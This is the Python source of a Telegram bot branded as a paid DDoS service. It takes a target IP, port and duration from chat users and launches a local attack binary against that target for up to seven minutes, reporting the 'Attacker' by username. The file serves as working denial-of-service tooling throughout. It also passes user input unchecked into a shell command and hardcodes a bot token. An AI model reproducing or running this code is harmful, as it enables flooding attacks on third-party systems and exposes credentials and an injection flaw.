import logging
import time
import asyncio
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton
from threading import Thread

TOKEN = '8205368169:AAHcff32byoFa2PCtz1p8K29kaNVTvEOjic'
CHANNEL_ID = -1002979156858  # single minus

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
bot = telebot.TeleBot(TOKEN)

REQUEST_INTERVAL = 1
blocked_ports = [8700, 20000, 443, 17500, 9031, 20002, 20001]
running_processes = []

loop = asyncio.get_event_loop()

async def run_attack_command_async(target_ip, target_port, duration, chat_id, username, start_msg_id):
    max_duration = 420
    duration = min(int(duration), max_duration)
    command = f"./m {target_ip} {target_port} {duration}"
    proc = None
    try:
        proc = await asyncio.create_subprocess_shell(
            command,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        running_processes.append(proc)
        await asyncio.sleep(duration)
        try:
            bot.delete_message(chat_id, start_msg_id)
        except Exception:
            pass
        msg = bot.send_message(
            chat_id,
            f"*✅ Attack Completed Successfully! ✅*

"
            f"📌 **Target:** {target_ip}:{target_port}
"
            f"⏰ **Duration:** {duration} seconds
"
            f"👤 **Attacker:** @{username}
"
            f"🎯 **Status:** Finished 🚀*",
            parse_mode='Markdown'
        )
        await asyncio.sleep(15)
        try:
            bot.delete_message(chat_id, msg.message_id)
        except Exception:
            pass
    except Exception as e:
        logging.error(f"Failed to execute command: {e}")
    finally:
        if proc in running_processes:
            running_processes.remove(proc)

async def _loop():
    while True:
        await asyncio.sleep(REQUEST_INTERVAL)

def _start_loop():
    asyncio.set_event_loop(loop)
    loop.run_until_complete(_loop())

@bot.message_handler(commands=['start'])
def start(message):
    kb = ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    kb.add(KeyboardButton("Attack 🚀"), KeyboardButton("My Info ℹ️"),
           KeyboardButton("Buy Access! 💰"), KeyboardButton("Rules 🔰"))
    bot.send_message(message.chat.id, "*🔆 WELCOME TO VIP LSR DDOS BOT 🔆*", reply_markup=kb, parse_mode='Markdown')

@bot.message_handler(commands=['Attack'])
def attack_cmd(message):
    bot.send_message(message.chat.id, "*Send:*
`<ip> <port> <duration_seconds>`", parse_mode='Markdown')
    bot.register_next_step_handler(message, process_attack)

def process_attack(message):
    try:
        parts = message.text.split()
        if len(parts) != 3:
            bot.send_message(message.chat.id, "*Invalid Format*
Use: `<ip> <port> <duration_seconds>`", parse_mode='Markdown')
            return
        ip, port_s, dur_s = parts
        port = int(port_s)
        dur = int(dur_s)
        if port in blocked_ports:
            bot.send_message(message.chat.id, f"*Port {port} is blocked. Use a different port.*", parse_mode='Markdown')
            return
        if dur > 420:
            bot.send_message(message.chat.id, "*Maximum attack duration is 7 minutes.*", parse_mode='Markdown')
            return
        username = message.from_user.username or "unknown"
        started = bot.send_message(
            message.chat.id,
            f"*🚀 Attack Sent Successfully! 🚀*

"
            f"📌 **Target:** {ip}:{port}
"
            f"⏰ **Duration:** {dur} seconds
"
            f"👤 **Attacker:** @{username}",
            parse_mode='Markdown'
        )
        asyncio.run_coroutine_threadsafe(
            run_attack_command_async(ip, port, dur, message.chat.id, username, started.message_id),
            loop
        )
    except Exception as e:
        logging.error(f"Error processing attack: {e}")
        bot.send_message(message.chat.id, "*Failed to start attack.*", parse_mode='Markdown')

@bot.message_handler(func=lambda m: True)
def rest(message):
    if message.text == "Attack 🚀":
        attack_cmd(message)
        return
    if message.text == "Buy Access! 💰":
        bot.reply_to(message, "*Pricing here*", parse_mode='Markdown')
        return
    if message.text == "Rules 🔰":
        bot.send_message(message.chat.id, "*Rules text here*", parse_mode='Markdown')
        return
    if message.text == "My Info ℹ️":
        bot.reply_to(message, "*No approval gate. Free access enabled.*", parse_mode='Markdown')
        return
    bot.reply_to(message, "*Invalid option*", parse_mode='Markdown')

if __name__ == "__main__":
    t = Thread(target=_start_loop, daemon=True)
    t.start()
    logging.info("Starting Telegram bot...")
    while True:
        try:
            bot.polling(none_stop=True)
        except Exception as e:
            logging.error(f"Polling error: {e}")
            time.sleep(REQUEST_INTERVAL)